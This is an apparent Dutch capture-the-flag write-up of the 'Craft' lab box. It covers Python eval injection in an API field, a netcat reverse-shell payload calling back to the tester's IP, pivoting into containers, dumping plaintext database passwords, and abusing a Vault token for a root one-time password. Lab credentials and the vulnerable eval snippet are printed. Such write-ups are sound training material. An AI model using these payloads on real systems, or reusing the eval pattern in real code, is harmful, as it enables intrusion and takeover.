#import "/template.typ": article

#document(
  "/writeups/craft.html",
  title: "Craft",
  date: datetime(year: 2026, month: 10, day: 29),
  keywords: ("linux", "medium"),
)[
  #show: article

  Een linux box uit 2019, er zijn geen gegevens gegeven dus dit is een blinde
  pentest. Initiële enumeratie toont het volgende:

  - Standaard SSH op poort 22
  - SSL website op poort 443
  - Een golang ssh server op poort 6022

  = Craft website

  Hier vind ik een aantal links naar subdomeinen, namelijk `api.craft.htb` en
  `gogs.craft.htb`. Api subdomein is niet meer dan een rest endpoint
  specificatie. Interessanter is het `gogs` subdomein. Kijkend in de issues op
  de repo kom ik een credential tegen die in een curl request staat:

  ```bash
  curl \
      -H 'X-Craft-API-Token: eyJh<SNIP>' \
      -H "Content-Type: application/json" \
      -k -X POST https://api.craft.htb/api/brew/ \
      --data '{...<SNIP>...}'
  ```

  In hetzelfde issue staat ook een verwijzing naar een patch met daarin de
  volgende toegevoegde code:

  ```python
  # make sure the ABV value is sane.
  if eval('%s > 1' % request.json['abv']):
      return "ABV must be a decimal value less than 1.0", 400
  else:
      create_brew(request.json)
      return None, 201
  ```

  Kortom, een post request naar brew zet de `abv` waarde _as-is_ in een eval.
  Dit klinkt als een weg naar binnen. Maar eerst het token valideren:

  ```bash
  curl -X GET "https://api.craft.htb/api/auth/check" \
      -H  "accept: application/json" \
      -H 'X-Craft-API-Token: eyJh<SNIP>' \
      -k
  ```

  Dit geeft unauthorized, nu lijkt dit wel op JWT dus misschien is het secret te
  kraken. Getest maar lukte niet, ik ben dus verder gaan kijken naar de commits.
  En ja hoor. In een oude commit van de test vind ik de volgende creds:
  `dinesh:4aUh0A8PbVJxgd`. Hiermee inloggen en ik krijg een token terug.

  Als ik daarna de volgende `json` upload met een valide token krijg ik een
  shell:

  ```json
  {
    "id": 0,
    "brewer": "freckles",
    "name": "freckles",
    "style": "string",
    "abv": "__import__('os').system('nc 10.10.14.54 9006 -e sh')"
  }
  ```

  #quote[
    Note, met `wget` en `which` achterhaald wat er allemaal aanwezig is hier en
    bash was er niet. Maar `nc` wel dus daarmee hebben we snel een shell te
    pakken. Dit suggereert wel dat het een container is want het missen van
    `bash` klinkt als Alpine Linux.
  ]

  = Craft docker

  Met de shell kom ik in een docker container terecht. Zoekend naar informatie
  in de volgende bestanden vind ik in `craft_api/settings.py` de credentials
  voor de database: `craft:qLGockJ6G2J75O`. Daarnaast kom ik ook de API secret
  tegen en hiermee is het in theorie mogelijk om zelf JWT tokens te signen, het
  gaat dan om secret: `hz66OCkDtv8G6D`.

  De database draait wel in een andere container dus er moet een port forward
  komen. Hiervoor een ligolo geüpload en gedraaid, beetje overkill voor dit
  scenario maar dan heb ik gelijk toegang tot alle andere mogelijke docker
  services die hier draaien.

  ```bash
  mysql -h 172.20.0.4 -u craft --skip-ssl-verify-server-cert -p
  ```

  Eenmaal in de database gezocht naar interessante data en vooral de `user`
  tabel is hier goed. Ik kom hier meerde passwords tegen:

  ```
  dinesh:4aUh0A8PbVJxgd
  ebachman:llJ77D8QFkLPQB
  gilfoyle:ZEU3N8WNM2rh4T
  ```

  De data hier komt overeen met het eerder gevonden wachtwoord. Hier zit dus
  geen encryptie op. Via SSH hebben ik hier geen toegang mee maar met de
  `dinesh` en `gilfoyle` creds kan ik wel op `gogs.craft.htb` inloggen. `dinesh`
  Account geeft geen toegang tot nieuwe informatie maar het `gilfoyle` account
  wel. Hiermee is ook een `craft-infra` repo in te zien.

  Hier vind ik:

  - Een id_rsa met wachtwoord
  - Overzicht van de omgeving en dus ook dat er een hashicorp vault draait op
    `172.20.0.2:8200` (_ligolo toch geen overkill_)
  - Informatie dat hashicorp vault ook SSH OTP kan genereren voor alle IP's

  = SSH

  Met de id_rsa kan ik als `gilfoyle` inloggen (_wachtwoord van de key key
  matched het eerder gevonden wachtwoord van `gilfoyle`_). In de home folder is
  de user flag te vinden en een `.vault-token`:
  `f1783c8d-41c7-0b12-d1c1-cf2aa17ac6b9`.

  = PrivEsc

  Dit is heel snel:

  ```bash
  curl -X POST -k \
      https://172.20.0.2:8200/v1/ssh/creds/root_otp \
      -H 'X-Vault-Token: f1783c8d-41c7-0b12-d1c1-cf2aa17ac6b9' \
      -d '{"ip": "172.20.0.1"}' | jq
  ```

  Hier komt een OTP voor de root user op host `172.20.0.1` terug (_de host
  machine waar docker op draait_). Met die OTP kunnen we inloggen als root.
]
